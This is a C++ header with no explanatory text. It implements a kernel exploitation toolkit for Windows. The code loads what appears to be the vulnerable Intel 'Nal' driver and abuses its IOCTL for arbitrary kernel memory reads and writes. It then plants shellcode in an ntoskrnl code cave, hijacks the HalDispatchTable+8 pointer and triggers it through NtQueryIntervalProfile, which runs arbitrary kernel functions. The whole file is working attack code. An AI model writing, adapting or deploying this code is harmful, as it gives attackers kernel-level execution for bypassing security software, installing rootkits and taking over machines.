#pragma once
#define WIN32_LEAN_AND_MEAN
#include <Windows.h>
#include <winternl.h>
#include <Psapi.h>
#include <string>
#include <vector>
#include <fstream>
#include <cstdint>
#pragma comment(lib,"Psapi.lib")
#pragma comment(lib,"ntdll.lib")
extern "C" NTSTATUS NTAPI NtLoadDriver(PUNICODE_STRING);
extern "C" NTSTATUS NTAPI NtUnloadDriver(PUNICODE_STRING);
extern "C" NTSTATUS NTAPI RtlAdjustPrivilege(ULONG,BOOLEAN,BOOLEAN,PBOOLEAN);
extern "C" NTSTATUS NTAPI NtQueryIntervalProfile(ULONG,PULONG);
namespace kex {
constexpr DWORD   IOCTL_CODE=0x80862007;
constexpr wchar_t DEV_PATH[]=L"\\\\.\\Nal";
constexpr wchar_t REG_KEY[] =L"SYSTEM\\CurrentControlSet\\Services\\Nal";
constexpr wchar_t REG_NT[]  =L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Nal";
static HANDLE hDev=INVALID_HANDLE_VALUE;
#pragma pack(push,1)
struct BufCopy  {uint64_t op,rsv,src,dst,len;};
struct BufPhys  {uint64_t op,rsv,phys,virt;};
struct BufMap   {uint64_t op,rsv,ret,virt,phys;uint32_t sz;};
struct BufUnmap {uint64_t op,r1,r2,virt,r3;uint32_t sz;};
#pragma pack(pop)
struct KParams{uint64_t fn,a0,a1,a2,a3,result;};
static const uint8_t kShell[]={
    0x55,0x48,0x8B,0xEC,
    0x53,0x56,
    0x48,0x83,0xEC,0x30,
    0x48,0xBB,
    0,0,0,0,0,0,0,0,
    0x48,0x8B,0x03,
    0x48,0x8B,0x4B,0x08,
    0x48,0x8B,0x53,0x10,
    0x4C,0x8B,0x43,0x18,
    0x4C,0x8B,0x4B,0x20,
    0xFF,0xD0,
    0x48,0x89,0x43,0x28,
    0x48,0x83,0xC4,0x30,
    0x5E,0x5B,0x5D,
    0x33,0xC0,0xC3
};
constexpr size_t kShellParamOff=12;
constexpr size_t kShellSz=sizeof(kShell);
constexpr size_t kParamSz=sizeof(KParams);
constexpr size_t kCaveMin=kShellSz+kParamSz;
static bool Ctl(void* b,DWORD sz){DWORD r=0;return DeviceIoControl(hDev,IOCTL_CODE,b,sz,b,sz,&r,nullptr);}
static bool MemCpy(uint64_t dst,uint64_t src,uint64_t len){BufCopy b{0x33,0,src,dst,len};return Ctl(&b,sizeof(b));}
static bool GetPa(uint64_t kva,uint64_t* pa){BufPhys b{0x37,0,0,kva};if(!Ctl(&b,sizeof(b)))return false;*pa=b.phys;return *pa!=0;}
static uint64_t MapPa(uint64_t pa,uint32_t sz){BufMap b{0x3B,0,0,0,pa,sz};return Ctl(&b,sizeof(b))?b.virt:0;}
static bool UnmapVa(uint64_t va,uint32_t sz){BufUnmap b{0x3F,0,0,va,0,sz};return Ctl(&b,sizeof(b));}
static bool KRead(uint64_t src,void* dst,uint32_t sz){return MemCpy(reinterpret_cast<uint64_t>(dst),src,sz);}
static bool KWriteRO(uint64_t dst,const void* src,uint32_t sz){
    uint64_t pa=0;if(!GetPa(dst,&pa)||!pa)return false;
    uint64_t m=MapPa(pa,sz);if(!m)return false;
    bool ok=MemCpy(m,reinterpret_cast<uint64_t>(src),sz);
    UnmapVa(m,sz);return ok;
}
static bool KWrite(uint64_t dst,const void* src,uint64_t sz){return KWriteRO(dst,src,static_cast<uint32_t>(sz));}
static uint64_t NtBase(){
    LPVOID d[1024];DWORD n=0;
    if(!EnumDeviceDrivers(d,sizeof(d),&n))return 0;
    for(DWORD i=0;i<n/sizeof(LPVOID);i++){
        char nm[MAX_PATH]{};GetDeviceDriverBaseNameA(d[i],nm,MAX_PATH);
        if(!_stricmp(nm,"ntoskrnl.exe")||!_stricmp(nm,"ntkrnlpa.exe"))return(uint64_t)d[i];
    }
    return 0;
}
static uint64_t NtExport(uint64_t base,const char* nm){
    wchar_t sys[MAX_PATH];GetSystemDirectoryW(sys,MAX_PATH);
    std::wstring path=std::wstring(sys)+L"\\ntoskrnl.exe";
    HMODULE m=LoadLibraryExW(path.c_str(),nullptr,DONT_RESOLVE_DLL_REFERENCES);
    if(!m)return 0;
    auto p=(uint64_t)GetProcAddress(m,nm);
    uint64_t off=p?p-(uint64_t)m:0;
    FreeLibrary(m);return off?base+off:0;
}
static uint64_t FindCave(uint64_t base,size_t need){
    wchar_t sys[MAX_PATH];GetSystemDirectoryW(sys,MAX_PATH);
    std::wstring path=std::wstring(sys)+L"\\ntoskrnl.exe";
    std::ifstream f(path,std::ios::binary|std::ios::ate);if(!f)return 0;
    size_t fsz=(size_t)f.tellg();f.seekg(0);
    std::vector<uint8_t> raw(fsz);f.read((char*)raw.data(),fsz);
    auto* dos=(IMAGE_DOS_HEADER*)raw.data();
    auto* nt=(IMAGE_NT_HEADERS64*)(raw.data()+dos->e_lfanew);
    auto* sec=IMAGE_FIRST_SECTION(nt);
    for(WORD i=0;i<nt->FileHeader.NumberOfSections;i++,sec++){
        if(!(sec->Characteristics&IMAGE_SCN_CNT_CODE)||!sec->SizeOfRawData)continue;
        size_t run=0,start=0;
        for(size_t j=0;j<sec->SizeOfRawData;j++){
            if(raw[sec->PointerToRawData+j]==0xCC){if(!run)start=j;if(++run>=need)return base+sec->VirtualAddress+start;}
            else run=0;
        }
    }
    return 0;
}
static uint64_t CallKernel(uint64_t fn,uint64_t a0=0,uint64_t a1=0,uint64_t a2=0,uint64_t a3=0){
    uint64_t ntb=NtBase();if(!ntb)return 0;
    uint64_t cave=FindCave(ntb,kCaveMin);if(!cave)return 0;
    std::vector<uint8_t> live(kCaveMin,0);
    KRead(cave,live.data(),(uint32_t)kCaveMin);
    for(size_t i=0;i<kShellSz;i++)if(live[i]!=0xCC)return 0;
    uint64_t kpAddr=cave+kShellSz;
    uint8_t sc[kShellSz];memcpy(sc,kShell,kShellSz);memcpy(sc+kShellParamOff,&kpAddr,8);
    if(!KWriteRO(cave,sc,(uint32_t)kShellSz))return 0;
    KParams params{fn,a0,a1,a2,a3,0};
    if(!KWriteRO(kpAddr,&params,(uint32_t)kParamSz))return 0;
    uint64_t halDisp=NtExport(ntb,"HalDispatchTable")+8;
    uint64_t orig=0;KRead(halDisp,&orig,8);
    if(!orig){KWriteRO(cave,live.data(),(uint32_t)kCaveMin);return 0;}
    KWriteRO(halDisp,&cave,8);
    ULONG interval=0;NtQueryIntervalProfile(0x1337,&interval);
    KWriteRO(halDisp,&orig,8);
    uint64_t result=0;KRead(kpAddr+offsetof(KParams,result),&result,8);
    KWriteRO(cave,live.data(),(uint32_t)kCaveMin);return result;
}
static bool RegSet(const wchar_t* sub,const wchar_t* nm,DWORD ty,const void* d,DWORD sz){
    HKEY k=nullptr;
    if(RegCreateKeyExW(HKEY_LOCAL_MACHINE,sub,0,nullptr,0,KEY_SET_VALUE,nullptr,&k,nullptr)!=ERROR_SUCCESS)return false;
    bool ok=RegSetValueExW(k,nm,0,ty,(const BYTE*)d,sz)==ERROR_SUCCESS;
    RegCloseKey(k);return ok;
}
static bool IsAdmin(){
    BOOL a=FALSE;PSID s=nullptr;
    SID_IDENTIFIER_AUTHORITY auth=SECURITY_NT_AUTHORITY;
    if(AllocateAndInitializeSid(&auth,2,SECURITY_BUILTIN_DOMAIN_RID,DOMAIN_ALIAS_RID_ADMINS,0,0,0,0,0,0,&s)){CheckTokenMembership(nullptr,s,&a);FreeSid(s);}
    return a!=FALSE;
}
static bool Load(const std::wstring& path){
    if(!IsAdmin())return false;
    RegDeleteTreeW(HKEY_LOCAL_MACHINE,REG_KEY);
    BOOLEAN p=FALSE;RtlAdjustPrivilege(10,TRUE,FALSE,&p);
    std::wstring np=L"\\??\\"+path;
    DWORD t=1,st=3,e=1;
    if(!RegSet(REG_KEY,L"ImagePath",REG_EXPAND_SZ,np.c_str(),(DWORD)((np.size()+1)*2))||
       !RegSet(REG_KEY,L"Type",REG_DWORD,&t,4)||
       !RegSet(REG_KEY,L"Start",REG_DWORD,&st,4)||
       !RegSet(REG_KEY,L"ErrorControl",REG_DWORD,&e,4))return false;
    UNICODE_STRING us{};RtlInitUnicodeString(&us,const_cast<PWSTR>(REG_NT));
    NTSTATUS s=NtLoadDriver(&us);
    if(!NT_SUCCESS(s)&&s!=(NTSTATUS)0xC0000010){RegDeleteTreeW(HKEY_LOCAL_MACHINE,REG_KEY);return false;}
    hDev=CreateFileW(DEV_PATH,GENERIC_READ|GENERIC_WRITE,0,nullptr,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,nullptr);
    return hDev!=INVALID_HANDLE_VALUE;
}
static void Unload(){
    if(hDev!=INVALID_HANDLE_VALUE){CloseHandle(hDev);hDev=INVALID_HANDLE_VALUE;}
    BOOLEAN p=FALSE;RtlAdjustPrivilege(10,TRUE,FALSE,&p);
    UNICODE_STRING us{};RtlInitUnicodeString(&us,const_cast<PWSTR>(REG_NT));
    NtUnloadDriver(&us);RegDeleteTreeW(HKEY_LOCAL_MACHINE,REG_KEY);
}
}
